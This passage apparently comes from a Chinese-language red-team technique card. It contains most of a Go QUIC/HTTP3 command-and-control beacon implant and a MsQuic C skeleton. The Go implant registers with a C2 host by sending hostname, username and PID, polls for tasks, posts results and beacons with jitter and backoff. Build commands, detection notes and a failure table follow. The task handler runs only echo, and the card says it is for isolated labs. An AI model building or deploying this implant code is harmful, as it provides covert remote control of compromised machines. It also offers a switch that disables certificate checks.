	return fail(2, "E_NET", "QUIC 传输失败: %v", err)
}
// doJSON 经 http3.Transport.RoundTrip 发请求；读完或关闭 resp.Body 才能释放 QUIC 流。
func doJSON(ctx context.Context, client *http.Client, method, rawURL, token string, body []byte, maxFrame int) (int, []byte, time.Duration, error) {
	start := time.Now()
	var r io.Reader
	if body != nil { r = bytes.NewReader(body) }
	req, err := http.NewRequestWithContext(ctx, method, rawURL, r)
	if err != nil { return 0, nil, 0, fail(1, "E_ARG", "构造 HTTP/3 请求失败: %v", err) }
	req.Header.Set("Authorization", "Bearer "+token) // D04 预共享令牌，日志绝不打印该头
	req.Header.Set("User-Agent", userAgent)
	if body != nil { req.Header.Set("Content-Type", "application/json; charset=utf-8") } // D03 §4.1
	resp, err := client.Do(req)
	dur := time.Since(start)
	if err != nil {
		if errors.Is(err, context.DeadlineExceeded) || errors.Is(err, context.Canceled) {
			return 0, nil, dur, fail(2, "E_TIMEOUT", "请求超时或取消: %v", err)
		}
		return 0, nil, dur, classifyTLSError(err)
	}
	defer resp.Body.Close()
	limited, err := io.ReadAll(io.LimitReader(resp.Body, int64(maxFrame)+1)) // 防止响应体内存放大
	if err != nil { return resp.StatusCode, nil, dur, fail(2, "E_NET", "读取响应体失败: %v", err) }
	if len(limited) > maxFrame { return resp.StatusCode, nil, dur, fail(3, "E_FRAME", "响应体超过 <MAX_FRAME>") }
	return resp.StatusCode, limited, dur, nil
}
```
```go
// quic_beacon.go 第 3/4 段：D03 信封、注册、任务处理与单轮 beacon
// D03 信封。rc 用指针以区分“缺省”与“成功 0”，result/error 必须显式给 rc/err。
type envelope struct {
	V int `json:"v"`
	Type string `json:"type"`
	SID string `json:"sid"`
	TID string `json:"tid"`
	Seq int `json:"seq"`
	Total int `json:"total"`
	Enc string `json:"enc"`
	TS int64 `json:"ts"`
	RC *int `json:"rc,omitempty"`
	Err string `json:"err,omitempty"`
	Data json.RawMessage `json:"data"`
}
func parseEnvelope(body []byte) (*envelope, error) {
	if len(body) == 0 || !utf8.Valid(body) || bytes.HasPrefix(body, []byte{0xEF, 0xBB, 0xBF}) {
		return nil, fail(3, "E_JSON", "响应体为空、非 UTF-8 或带 BOM")
	}
	if err := checkDuplicateKeys(body); err != nil { return nil, fail(3, "E_JSON", "信封含重复键或顶层非对象") }
	var e envelope
	if err := json.Unmarshal(body, &e); err != nil { return nil, fail(3, "E_JSON", "信封 JSON 解析失败: %v", err) }
	if e.V != 1 { return nil, fail(3, "E_VERSION", "信封版本 v=%d 不受支持", e.V) }
	switch e.Type { case "beacon", "task", "result", "ack", "error": default: return nil, fail(3, "E_TYPE", "未知 type=%q", e.Type) }
	if e.SID != "" && !reHex16.MatchString(e.SID) { return nil, fail(1, "E_ARG", "信封 sid 格式非法") }
	if e.SID == "" && e.Type != "error" { return nil, fail(1, "E_ARG", "非 error 信封 sid 不能为空") }
	if e.TID != "" && !reHex16.MatchString(e.TID) { return nil, fail(1, "E_ARG", "信封 tid 格式非法") }
	if (e.Type == "task" || e.Type == "result") && e.TID == "" { return nil, fail(1, "E_ARG", "task/result 必须有 tid") }
	if e.Total < 1 || e.Total > 1024 || e.Seq < 0 || e.Seq >= e.Total { return nil, fail(3, "E_FRAG", "seq/total 越界") }
	if e.Enc != "utf8" && e.Enc != "json" && e.Enc != "b64" { return nil, fail(1, "E_ARG", "enc 取值非法") }
	if len(e.Data) == 0 { return nil, fail(1, "E_ARG", "信封缺少 data 字段") }
	if e.Type == "result" || e.Type == "error" {
		if e.RC == nil || *e.RC < 0 || *e.RC > 4 || e.Err == "" { return nil, fail(1, "E_ARG", "result/error 的 rc/err 缺失或越界") }
	}
	return &e, nil
}
func envelopeError(e *envelope) error {
	rc := 0
	if e.RC != nil { rc = *e.RC }
	var msg string
	_ = json.Unmarshal(e.Data, &msg)
	return &cardError{code: rc, short: e.Err, msg: msg}
}
func statusFallbackError(status int, body []byte) error {
	if e, err := parseEnvelope(body); err == nil && e.Type == "error" { return envelopeError(e) }
	switch status {
	case 400: return fail(3, "E_ARG", "服务端返回 400 且无合法 error 信封")
	case 401: return fail(4, "E_AUTH", "服务端返回 401")
	case 404: return fail(1, "E_NOT_FOUND", "服务端返回 404")
	case 409: return fail(2, "E_TIMEOUT", "服务端返回 409（租约/重投冲突兜底）")
	case 413: return fail(3, "E_FRAME", "服务端返回 413（帧超限）")
	case 429: return fail(2, "E_RATE_LIMIT", "服务端返回 429（限流）")
	case 503: return fail(2, "E_INTERNAL", "服务端返回 503")
	default: return fail(2, "E_NET", "服务端返回未预期状态码 %d", status)
	}
}
func marshalBeacon(c *config, lastRC int) ([]byte, error) {
	data, err := json.Marshal(map[string]any{"status": "idle", "load": 0, "last_rc": lastRC})
	if err != nil { return nil, fail(3, "E_JSON", "beacon data 编码失败") }
	return json.Marshal(envelope{V: 1, Type: "beacon", SID: c.SessionID, TID: "", Seq: 0, Total: 1,
		Enc: "json", TS: time.Now().UnixMilli(), Data: data})
}
func marshalResult(c *config, tid string, rc int, short, text string) ([]byte, error) {
	data, err := json.Marshal(text)
	if err != nil { return nil, fail(3, "E_JSON", "result data 编码失败") }
	return json.Marshal(envelope{V: 1, Type: "result", SID: c.SessionID, TID: tid, Seq: 0, Total: 1,
		Enc: "utf8", TS: time.Now().UnixMilli(), RC: &rc, Err: short, Data: data})
}
func (c *config) baseURL() string {
	return "https://" + net.JoinHostPort(c.C2Host, strconv.Itoa(int(c.C2Port))) + c.URI
}
func (c *config) remoteAddr() string { return net.JoinHostPort(c.C2Host, strconv.Itoa(int(c.C2Port))) }
// doRegister 用 D04 第 3 节独立 JSON 对象（不是信封），成功后采用服务端下发的生效参数。
func doRegister(ctx context.Context, c *config, client *http.Client, sink *logSink, remote string) error {
	h := fnv.New64a()
	_, _ = h.Write([]byte(c.C2Host + "|" + component))
	host, _ := os.Hostname()
	user := os.Getenv("USER")
	if user == "" { user = os.Getenv("USERNAME") }
	osName := "linux"
	if os.PathSeparator == '\\' { osName = "windows" }
	body, err := json.Marshal(map[string]any{"v": 1, "implant_id": fmt.Sprintf("impl-%016x", h.Sum64()),
		"hostname": host, "username": user, "os": osName, "arch": "x64", "pid": os.Getpid(),
		"interval": c.BeaconInterval, "jitter": c.Jitter})
	if err != nil { return fail(3, "E_JSON", "注册对象编码失败") }
	code, resp, dur, err := doJSON(ctx, client, http.MethodPost, c.baseURL()+"/register", c.AuthToken, body, int(c.MaxFrame))
	if err != nil { return err }
	if code != http.StatusOK { return statusFallbackError(code, resp) }
	var reg struct { V int `json:"v"`; SID string `json:"sid"`; Interval uint32 `json:"interval"`; Jitter uint32 `json:"jitter"`; MaxFrame uint32 `json:"max_frame"` }
	if err := json.Unmarshal(resp, &reg); err != nil || reg.V != 1 || !reHex16.MatchString(reg.SID) {
		return fail(3, "E_VERIFY", "注册响应缺少合法 v/sid")
	}
	c.SessionID = reg.SID
	if reg.Interval >= 1 && reg.Interval <= 86400 { c.BeaconInterval = reg.Interval }
	if reg.Jitter >= 0 && reg.Jitter <= 90 { c.Jitter = reg.Jitter }
	if reg.MaxFrame >= 1024 && reg.MaxFrame <= 4194304 { c.MaxFrame = reg.MaxFrame }
	sink.write("INFO", "register.ok", c.SessionID, "", 0, "session registered", "", remote, len(resp), dur.Milliseconds())
	return nil
}
// handleTask 只做 echo 骨架，不创建进程；D03 §8.3 要求的单分片边界在此固定。
func handleTask(ctx context.Context, c *config, client *http.Client, sink *logSink, e *envelope) error {
	if e.SID != c.SessionID || e.Seq != 0 || e.Total != 1 || e.Enc != "json" {
		return fail(3, "E_FRAG", "本卡只处理单分片 enc=json 且 sid 匹配的 task")
	}
	var task struct { Command string `json:"command"`; Args []string `json:"args"` }
	if err := json.Unmarshal(e.Data, &task); err != nil { return fail(3, "E_JSON", "task data 解析失败") }
	if len(task.Command) < 1 || len(task.Command) > 128 || len(task.Args) > 32 { return fail(1, "E_ARG", "command/args 非法") }
	rc, short, text := 1, "E_ARG", "unsupported command in skeleton"
	if task.Command == "echo" { rc, short, text = 0, "E_OK", strings.Join(task.Args, " ") }
	resultBody, err := marshalResult(c, e.TID, rc, short, text)
	if err != nil { return err }
	code, resp, dur, err := doJSON(ctx, client, http.MethodPost, c.baseURL()+"/result", c.AuthToken, resultBody, int(c.MaxFrame))
	if err != nil {
		sink.write("ERROR", "result.error", c.SessionID, e.TID, errCode(err), "result request failed", errShort(err), c.remoteAddr(), 0, dur.Milliseconds())
		return err
	}
	if code == http.StatusOK || code == http.StatusAccepted {
		var ack struct { Data struct { Received bool `json:"received"`; TaskState string `json:"task_state"` } `json:"data"` }
		_ = json.Unmarshal(resp, &ack)
		if code == http.StatusAccepted || !ack.Data.Received {
			sink.write("WARN", "result.partial", c.SessionID, e.TID, 0, "result not completed", "E_TIMEOUT", c.remoteAddr(), len(resp), dur.Milliseconds())
		} else {
			sink.write("INFO", "result.ok", c.SessionID, e.TID, 0, "result acknowledged: task_state="+ack.Data.TaskState, "", c.remoteAddr(), len(resultBody), dur.Milliseconds())
		}
		return nil
	}
	ce := statusFallbackError(code, resp)
	if ce.code == 4 { return ce } // 401/403 鉴权失败向上退出 4
	sink.write("WARN", "result.rejected", c.SessionID, e.TID, ce.code, ce.msg, ce.short, c.remoteAddr(), len(resp), dur.Milliseconds())
	return nil
}
// round 为一轮：GET /healthz 探针（404/405 只告警）→ 注册 → POST /poll → 有任务则 POST /result。
func round(ctx context.Context, c *config, client *http.Client, sink *logSink) error {
	remote := c.remoteAddr()
	code, body, dur, err := doJSON(ctx, client, http.MethodGet, c.baseURL()+"/healthz", c.AuthToken, nil, int(c.MaxFrame))
	if err != nil {
		sink.write("WARN", "probe.error", c.SessionID, "", errCode(err), "GET healthz failed", errShort(err), remote, 0, dur.Milliseconds())
		return err
	}
	switch code {
	case http.StatusOK:
		sink.write("INFO", "probe.ok", c.SessionID, "", 0, "HTTP/3 GET healthz ok", "", remote, len(body), dur.Milliseconds())
	case http.StatusNotFound, http.StatusMethodNotAllowed:
		sink.write("WARN", "probe.unsupported", c.SessionID, "", 0, "GET healthz not implemented; continue", "", remote, len(body), dur.Milliseconds())
	default:
		sink.write("WARN", "probe.status", c.SessionID, "", 0, "unexpected GET status", "", remote, len(body), dur.Milliseconds())
	}
	if c.SessionID == "" {
		if err := doRegister(ctx, c, client, sink, remote); err != nil { return err }
	}
	beaconBody, err := marshalBeacon(c, 0)
	if err != nil { return err }
	code, body, dur, err = doJSON(ctx, client, http.MethodPost, c.baseURL()+"/poll", c.AuthToken, beaconBody, int(c.MaxFrame))
	if err != nil {
		sink.write("ERROR", "poll.error", c.SessionID, "", errCode(err), "POST poll failed", errShort(err), remote, 0, dur.Milliseconds())
		return err
	}
	if code == http.StatusNoContent {
		sink.write("INFO", "poll.empty", c.SessionID, "", 0, "no task pending", "", remote, 0, dur.Milliseconds())
		return nil
	}
	if code != http.StatusOK { return statusFallbackError(code, body) }
	e, err := parseEnvelope(body)
	if err != nil { return err }
	if e.Type != "task" { return fail(3, "E_TYPE", "/poll 200 响应不是 task 信封") }
	sink.write("INFO", "task.recv", e.SID, e.TID, 0, "task envelope parsed", "", remote, len(body), dur.Milliseconds())
	return handleTask(ctx, c, client, sink, e)
}
```
```go
// quic_beacon.go 第 4/4 段：可重试判断、退避、休眠与程序入口
// isRetryable 只对网络/超时/限流/服务端暂时不可用做退避；证书、ALPN、参数、鉴权错误不重试。
func isRetryable(err error) bool {
	if errCode(err) != 2 { return false }
	switch errShort(err) { case "E_NET", "E_TIMEOUT", "E_RATE_LIMIT", "E_INTERNAL": return true }
	return false
}
func backoffDuration(failures, jitter int, rng *rand.Rand) time.Duration {
	shift := failures - 1
	if shift > 5 { shift = 5 }
	d := baseBackoff << uint(shift)
	if d > maxBackoff { d = maxBackoff }
	if jitter > 0 { d = time.Duration(float64(d) * (1 + float64(rng.Intn(2*jitter+1)-jitter)/100)) }
	return d
}
func sleepCtx(ctx context.Context, d time.Duration) bool {
	t := time.NewTimer(d)
	defer t.Stop()
	select { case <-ctx.Done(): return false; case <-t.C: return true }
}
func run(args []string) int {
	sink := &logSink{out: os.Stderr, level: levelRank("INFO")}
	cfg, err := loadConfig(args, sink)
	if err != nil { sink.write("ERROR", "fatal", "", "", errCode(err), err.Error(), errShort(err), "", 0, 0); return errCode(err) }
	sink.level = levelRank(cfg.LogLevel)
	if cfg.Insecure { sink.write("WARN", "config.insecure", "", "", 0, "certificate validation disabled in lab only", "", "", 0, 0) }
	var caPEM []byte
	if cfg.TLSCA != "" {
		caPEM, err = os.ReadFile(cfg.TLSCA)
		if err != nil && !cfg.Insecure { sink.write("ERROR", "fatal", "", "", 3, "tls_ca unreadable: "+cfg.TLSCA, "E_VERIFY", "", 0, 0); return 3 }
	}
	tlsConf, err := buildTLSConfig(cfg, caPEM)
	if err != nil { sink.write("ERROR", "fatal", "", "", errCode(err), err.Error(), errShort(err), "", 0, 0); return errCode(err) }
	if cfg.Selftest { // 只读自检：不建连、不写日志文件
		sink.write("INFO", "selftest.ok", cfg.SessionID, "", 0,
			fmt.Sprintf("config+tls valid; alpn=%s; udp=%s; insecure=%t", cfg.ALPN, cfg.remoteAddr(), cfg.Insecure),
			"", cfg.remoteAddr(), 0, 0)
		return 0
	}
	if cfg.LogFile != "" {
		f, err := os.OpenFile(cfg.LogFile, os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0600)
		if err != nil { sink.write("ERROR", "fatal", "", "", 4, "log file open denied", "E_PERM", "", 0, 0); return 4 }
		defer f.Close()
		sink.mu.Lock(); sink.out = io.MultiWriter(os.Stderr, f); sink.mu.Unlock()
	}
	sink.write("INFO", "config.loaded", cfg.SessionID, "", 0, "auth_token=***; alpn="+cfg.ALPN, "", cfg.remoteAddr(), 0, 0)
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()
	client, tr := newHTTP3Client(cfg, tlsConf)
	defer func() { client.CloseIdleConnections(); _ = tr.Close() }() // 释放 QUIC 连接与 UDP 套接字
	rng := rand.New(rand.NewSource(time.Now().UnixNano()))
	failures, polls := 0, 0
	for {
		if ctx.Err() != nil { sink.write("INFO", "beacon.stop", cfg.SessionID, "", 0, "signal received", "", cfg.remoteAddr(), 0, 0); return 0 }
		if err := round(ctx, cfg, client, sink); err != nil {
			if !isRetryable(err) || ctx.Err() != nil {
				sink.write("ERROR", "fatal", cfg.SessionID, "", errCode(err), err.Error(), errShort(err), cfg.remoteAddr(), 0, 0)
				return errCode(err)
			}
			failures++
			if failures > maxNetFailures {
				sink.write("ERROR", "fatal", cfg.SessionID, "", errCode(err), "retry limit reached", errShort(err), cfg.remoteAddr(), 0, 0)
				return errCode(err)
			}
			d := backoffDuration(failures, cfg.Jitter, rng)
			sink.write("WARN", "beacon.backoff", cfg.SessionID, "", errCode(err), "retrying after backoff", errShort(err), cfg.remoteAddr(), 0, d.Milliseconds())
			if !sleepCtx(ctx, d) { sink.write("INFO", "beacon.stop", cfg.SessionID, "", 0, "stopped during backoff", "", cfg.remoteAddr(), 0, 0); return 0 }
			continue
		}
		failures, polls = 0, polls+1
		if cfg.MaxPolls > 0 && polls >= cfg.MaxPolls {
			sink.write("INFO", "beacon.stop", cfg.SessionID, "", 0, "max-polls reached", "", cfg.remoteAddr(), 0, 0)
			return 0
		}
		sleepMS := time.Duration(cfg.BeaconInterval) * time.Second
		if cfg.Jitter > 0 { sleepMS = time.Duration(float64(sleepMS) * (1 + float64(rng.Intn(2*cfg.Jitter+1)-cfg.Jitter)/100)) }
		sink.write("INFO", "beacon.sleep", cfg.SessionID, "", 0, "sleep before next poll", "", cfg.remoteAddr(), 0, sleepMS.Milliseconds())
		if !sleepCtx(ctx, sleepMS) { sink.write("INFO", "beacon.stop", cfg.SessionID, "", 0, "stopped during sleep", "", cfg.remoteAddr(), 0, 0); return 0 }
	}
}
func main() { os.Exit(run(os.Args[1:])) }
```
条件：仅在已授权隔离靶场对自建 UDP 443 的 QUIC/H3 端点运行；运行前设置 `CSKF_AUTH_TOKEN`，测试 CA 与证书 SAN 匹配；`--selftest` 只做只读校验，不建连、不写文件。
检测/噪声：出站 UDP 443 周期流、QUIC Initial 的 SNI/ALPN=h3 与 JA4/QUIC 指纹；Sysmon 3 不覆盖 UDP，须配防火墙/WFP 审计，观测字段见「对应检测观测」。

下面一个代码块是 MsQuic 2.x C 路径关键调用骨架，展示函数表打开、回调注册、凭据标志、流缓冲生命周期与引用计数释放顺序；标注为需 msquic 2.x SDK 与 `msquic.lib` 链接，本卡未编译。

```c
/* QUIC_MsQuic_skeleton.c — R-C2X-54 MsQuic C 路径关键调用骨架（需 msquic 2.x SDK，未编译）
 * 前置：msquic.h / msquic.lib（Windows）或 libmsquic.so（Linux）；C11 或 C++17 编译。
 * 边界：仅连自建本地 QUIC/H3 测试端点；默认启用平台证书链与 SAN 校验；
 *       QUIC_CREDENTIAL_FLAG_NO_CERTIFICATE_VALIDATION 只在 CSKF_LAB_NO_CERT_VALIDATION 宏下生效。
 * 简化：只做生命周期与回调骨架，不实现完整 QPACK/HTTP3 帧编解码，信封按 D03 对齐。
 */
#include <msquic.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#ifndef CSKF_C2_HOST_DEFAULT
#define CSKF_C2_HOST_DEFAULT "lab.test"   /* 靶场 DNS 名，须与自签证书 SAN 一致 */
#endif
#ifndef CSKF_C2_PORT_DEFAULT
#define CSKF_C2_PORT_DEFAULT 443          /* UDP 443；服务端同端口监听并放行出站 */
#endif
#ifndef CSKF_ALPN_DEFAULT
#define CSKF_ALPN_DEFAULT "h3"            /* 必须与服务端 ALPN 完全一致，否则握手失败 */
#endif
#ifndef CSKF_MAX_FRAME_DEFAULT
#define CSKF_MAX_FRAME_DEFAULT 1048576    /* D03 <MAX_FRAME>，接收缓冲上限 */
#endif
typedef struct QUIC_LAB_CTX {
    const QUIC_API *Api;  /* MsQuicOpen2 函数表，最后用 MsQuicClose 释放 */
    HQUIC Registration;   /* 生命期最长，必须晚于 Configuration/Connection 关闭 */
    HQUIC Configuration;  /* 持有 ALPN、QUIC_SETTINGS 与凭据，必须晚于 Connection 关闭 */
    HQUIC Connection;
    HQUIC Stream;
    const char *Host;     /* SNI 与证书 SAN 校验目标 */
    uint16_t Port;
    uint8_t *SendBuf;     /* 交给 StreamSend 后由 MsQuic 引用，SEND_COMPLETE 才可 free */
    size_t SendLen;
    uint8_t *RecvBuf;     /* 复制 RECEIVE.Buffers 的累积缓冲 */
    size_t RecvLen;
    int Connected, TransportShutdown, ShutdownComplete; /* 回调只置标志，主循环处理重连/释放 */
} QUIC_LAB_CTX;
/* 流回调：SEND_COMPLETE 释放发送缓冲；RECEIVE 复制并确认流控信用。
 * Event->RECEIVE.Buffers 只在本次回调内有效，绝不把指针存入 Ctx 留待以后解析。 */
static QUIC_STATUS QUIC_API stream_cb(HQUIC Stream, void *Context, QUIC_STREAM_EVENT *Event) {
    QUIC_LAB_CTX *ctx = (QUIC_LAB_CTX *)Context;
    switch (Event->Type) {
    case QUIC_STREAM_EVENT_SEND_COMPLETE:
        /* ClientContext 即 StreamSend 第 5 参数；提前 free 会造成释放后使用 */
        free(Event->SEND_COMPLETE.ClientContext);
        if (ctx->SendBuf == Event->SEND_COMPLETE.ClientContext) { ctx->SendBuf = NULL; ctx->SendLen = 0; }
        break;
    case QUIC_STREAM_EVENT_RECEIVE: {
        uint64_t consumed = 0;
        for (uint32_t i = 0; i < Event->RECEIVE.BufferCount; ++i) {
            const QUIC_BUFFER *b = &Event->RECEIVE.Buffers[i];
            /* 真实代码需按 HTTP/3 DATA 帧边界提取 D03 信封；HEADERS 的 QPACK 解码不在本卡实现；
             * 超 CSKF_MAX_FRAME_DEFAULT 按 E_FRAME 断开，这里只做有界累积示意 */
            if (ctx->RecvLen + b->Length <= CSKF_MAX_FRAME_DEFAULT) {
                memcpy(ctx->RecvBuf + ctx->RecvLen, b->Buffer, b->Length);
                ctx->RecvLen += b->Length;
            }
            consumed += b->Length;
        }
        /* 必须归还已消费字节的流控信用，否则接收窗口耗尽、对端发送停滞 */
        ctx->Api->StreamReceiveComplete(Stream, consumed);
        if (Event->RECEIVE.Flags & QUIC_RECEIVE_FLAG_FIN) { /* FIN：在此触发 D03 信封解析 */ }
        break;
    }
    case QUIC_STREAM_EVENT_SHUTDOWN_COMPLETE:
        ctx->Api->StreamClose(Stream); /* 流引用归零后再关句柄，之后不得再 Send/Start */
        ctx->Stream = NULL;
        break;
    default: break;
    }
    return QUIC_STATUS_SUCCESS;
}
/* 连接回调：CONNECTED 后开流；SHUTDOWN_INITIATED_BY_TRANSPORT 触发指数退避。
 * 回调内只置标志，不在 MsQuic 回调线程里 sleep 或做阻塞重连。 */
static QUIC_STATUS QUIC_API conn_cb(HQUIC Connection, void *Context, QUIC_CONNECTION_EVENT *Event) {
    QUIC_LAB_CTX *ctx = (QUIC_LAB_CTX *)Context;
    switch (Event->Type) {
    case QUIC_CONNECTION_EVENT_CONNECTED: { /* 1-RTT 握手完成，不是 ConnectionStart 返回即连上 */
        ctx->Connected = 1;
        QUIC_STATUS st = ctx->Api->StreamOpen(Connection, QUIC_STREAM_OPEN_FLAG_NONE, stream_cb, ctx, &ctx->Stream);
        if (QUIC_FAILED(st)) { ctx->TransportShutdown = 1; break; }
        st = ctx->Api->StreamStart(ctx->Stream, QUIC_STREAM_START_FLAG_NONE);
        if (QUIC_FAILED(st)) { ctx->TransportShutdown = 1; break; }
        /* SendBuf 须在外部拼好 D03 beacon 信封与 HTTP/3 请求帧（本骨架不含 QPACK）；
         * QUIC_SEND_FLAG_FIN 表示请求体结束，缓冲生命周期延续到 SEND_COMPLETE */
        if (ctx->SendBuf != NULL) {
            QUIC_BUFFER buf = { (uint32_t)ctx->SendLen, ctx->SendBuf };
            st = ctx->Api->StreamSend(ctx->Stream, &buf, 1, QUIC_SEND_FLAG_FIN, ctx->SendBuf);
            if (QUIC_FAILED(st)) { free(ctx->SendBuf); ctx->SendBuf = NULL; ctx->TransportShutdown = 1; }
        }
        break;
    }
    case QUIC_CONNECTION_EVENT_SHUTDOWN_INITIATED_BY_TRANSPORT:
        /* Status 为传输错误码：超时/UDP 不可达/重置时主循环按 2s/4s/8s/.../60s 重连；
         * 证书或 ALPN 握手失败属校验类，应记日志停止，不做无限重连。 */
        ctx->TransportShutdown = 1;
        break;
    case QUIC_CONNECTION_EVENT_SHUTDOWN_COMPLETE:
        ctx->ShutdownComplete = 1;
        ctx->Connected = 0;
        ctx->Api->ConnectionClose(Connection); /* 仅关 Connection；配置与注册由主循环收尾 */
        ctx->Connection = NULL;
        break;
    default: break;
    }
    return QUIC_STATUS_SUCCESS;
}
/* 启动链：MsQuicOpen2 → RegistrationOpen → ConfigurationOpen + LoadCredential
 *        → ConnectionOpen → ConnectionStart；任一失败按逆序释放已取得的句柄。 */
static QUIC_STATUS quic_lab_start(QUIC_LAB_CTX *ctx, const char *host, uint16_t port) {
    ctx->Host = host;
    ctx->Port = port;
    QUIC_STATUS st = MsQuicOpen2(&ctx->Api);
    if (QUIC_FAILED(st)) return st;
    ctx->RecvBuf = (uint8_t *)malloc(CSKF_MAX_FRAME_DEFAULT); /* 接收累积缓冲，按 D03 上限分配 */
    if (ctx->RecvBuf == NULL) { MsQuicClose(ctx->Api); ctx->Api = NULL; return QUIC_STATUS_OUT_OF_MEMORY; }
    QUIC_REGISTRATION_CONFIG regCfg = { "cskf-lab-quic", QUIC_EXECUTION_PROFILE_LOW_LATENCY };
    st = ctx->Api->RegistrationOpen(&regCfg, &ctx->Registration);
    if (QUIC_FAILED(st)) goto fail_api;
    QUIC_BUFFER alpn = { (uint32_t)strlen(CSKF_ALPN_DEFAULT), (uint8_t *)CSKF_ALPN_DEFAULT };
    QUIC_SETTINGS settings = { 0 };
    settings.IsSet.IdleTimeoutMs = 1; /* IsSet 位未置 1 时该值不生效；字段名以本机 2.x 头为准 */
    settings.IdleTimeoutMs = 30000;
    st = ctx->Api->ConfigurationOpen(ctx->Registration, &alpn, 1, &settings, sizeof(settings), ctx, &ctx->Configuration);
    if (QUIC_FAILED(st)) goto fail_reg;
    QUIC_CREDENTIAL_CONFIG cred = { 0 };
    cred.Type = QUIC_CREDENTIAL_TYPE_NONE;    /* 客户端不提供本地证书 */
    cred.Flags = QUIC_CREDENTIAL_FLAG_CLIENT; /* 默认由平台 TLS 栈校验服务端链与 SAN */
#ifdef CSKF_LAB_NO_CERTIFICATE_VALIDATION
    /* 仅限隔离靶场与自签测试证书：跳过链与 SAN 校验，有中间人冒充风险，不得进生产构建 */
    cred.Flags |= QUIC_CREDENTIAL_FLAG_NO_CERTIFICATE_VALIDATION;
#endif
    st = ctx->Api->ConfigurationLoadCredential(ctx->Configuration, &cred);
    if (QUIC_FAILED(st)) goto fail_cfg;
    st = ctx->Api->ConnectionOpen(ctx->Configuration, conn_cb, ctx, &ctx->Connection);
    if (QUIC_FAILED(st)) goto fail_cfg;
    /* Binding=NULL 由 MsQuic 自建 UDP 绑定；Family/ServerName 决定解析与 SNI/SAN；
     * ServerPort 为 UDP 443，出站须防火墙放行。 */
    st = ctx->Api->ConnectionStart(ctx->Connection, NULL, QUIC_ADDRESS_FAMILY_UNSPEC, ctx->Host, ctx->Port);
    if (QUIC_FAILED(st)) goto fail_conn;
    return QUIC_STATUS_SUCCESS;
fail_conn:
    ctx->Api->ConnectionClose(ctx->Connection); ctx->Connection = NULL;
fail_cfg:
    ctx->Api->ConfigurationClose(ctx->Configuration); ctx->Configuration = NULL;
fail_reg:
    ctx->Api->RegistrationClose(ctx->Registration); ctx->Registration = NULL;
fail_api:
    MsQuicClose(ctx->Api); ctx->Api = NULL;
    return st;
}
/* 停止链：先 Shutdown 并等 SHUTDOWN_COMPLETE，再按 Connection → Configuration
 * → Registration → MsQuicClose 顺序释放；跳过等待会造成回调悬空与引用未归零。 */
static void quic_lab_stop(QUIC_LAB_CTX *ctx) {
    if (ctx->Connection != NULL) {
        ctx->Api->ConnectionShutdown(ctx->Connection, QUIC_CONNECTION_SHUTDOWN_FLAG_NONE, 0);
        /* 主循环等待 ctx->ShutdownComplete 后再继续 */
    }
    if (ctx->Connection != NULL) ctx->Api->ConnectionClose(ctx->Connection);
    if (ctx->Configuration != NULL) ctx->Api->ConfigurationClose(ctx->Configuration);
    if (ctx->Registration != NULL) ctx->Api->RegistrationClose(ctx->Registration);
    free(ctx->SendBuf); /* 仅在确认无挂起 StreamSend 时释放 */
    free(ctx->RecvBuf);
    if (ctx->Api != NULL) MsQuicClose(ctx->Api);
    memset(ctx, 0, sizeof(*ctx));
}
```
条件：需 msquic 2.x SDK 与 `msquic.lib`（Linux 为 `libmsquic.so`），仅连自建 UDP 443 测试端点；默认校验证书链与 SAN，`CSKF_LAB_NO_CERTIFICATE_VALIDATION` 仅靶场宏控制；本卡未编译与运行。
检测/噪声：MsQuic 使用平台 TLS 栈（Schannel/OpenSSL），握手指纹与 Go 路径不同；产生 UDP 443 出站周期流与 QUIC Initial SNI/ALPN=h3，见「对应检测观测」。
构建：Go 路径 `go mod init cskf-quic-beacon && go get github.com/quic-go/quic-go@v0.47.0 && go build -o quic_beacon .`（Go 1.21+，quic-go v0.47.0，`http3.Transport` 固定 ALPN `h3`）；C 路径 `cl /nologo /std:c11 /utf-8 /DCSKF_C2_HOST_DEFAULT=\"lab.test\" /DCSKF_C2_PORT_DEFAULT=443 /DCSKF_ALPN_DEFAULT=\"h3\" QUIC_MsQuic_skeleton.c msquic.lib`（MSVC 19.3x + Windows SDK 10.0.22621 + msquic 2.x；Linux 用 `gcc -std=c11 QUIC_MsQuic_skeleton.c -lmsquic -o quic_lab`；编译产物不提交，本卡未执行构建）。
## 预期行为与失败分支

正常链路（Go 路径）：读配置（`config.loaded`，令牌写 `auth_token=***`）→ 构建 TLS 1.3（`NextProtos: ["h3"]`）与 `http3.Transport` → `GET <URI>/healthz` 探针（`probe.ok`；服务端无此端点时 `probe.unsupported` 告警后继续）→ 会话为空则 `POST <URI>/register` 取 `sid` 并采用服务端下发的 `interval`/`jitter`/`max_frame`（`register.ok`）→ `POST <URI>/poll` 发 `beacon` 信封，204 为 `poll.empty`，200 为 `task.recv` → `POST <URI>/result` 回 `result` 信封并收 `ack`（`result.ok`）→ 按 `interval × (1 ± jitter/100)` 休眠（`beacon.sleep`）→ 下一轮；`--max-polls N` 满 N 轮或收到中断信号时 `beacon.stop` 并退出 0。C 路径对应 `CONNECTED` 后开流、`RECEIVE` 复制缓冲、`SEND_COMPLETE` 释放发送缓冲、`SHUTDOWN_COMPLETE` 后按逆序关句柄。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 未知命令行参数、缺值、数值越界、`<ALPN>` 非 `h3`、缺 `<AUTH_TOKEN>`、`<INSECURE>` 未附 `--allow-insecure` | 立即退出 | 1 | `E_ARG`（`fatal`） |
| 显式 `--config`/`CSKF_CONFIG` 路径不存在或不可读 | 立即退出 | 1 | `E_ARG` |
| 配置带 BOM、非 UTF-8、超 1 MiB、重复键、顶层非对象或 JSON 畸形 | 立即退出 | 3 | `E_JSON` |
| `CSKF_*` 数字/布尔解析失败、JSON 字段类型不符 | 立即退出 | 3 | `E_VERIFY` |
| `<TLS_CA>` 文件不可读或 PEM 无效、链/SAN/`<TLS_PIN_SHA256>` 不匹配、ALPN 与服务端不一致 | 不重试，立即退出 | 3 | `E_VERIFY`（`fatal`） |
| UDP 443 被防火墙丢弃、DNS 失败、连接重置、请求超时 | 指数退避 2s/4s/8s/16s/32s（带抖动，上限 60s），连续 5 次失败退出 | 2 | `E_NET`/`E_TIMEOUT`（`beacon.backoff`） |
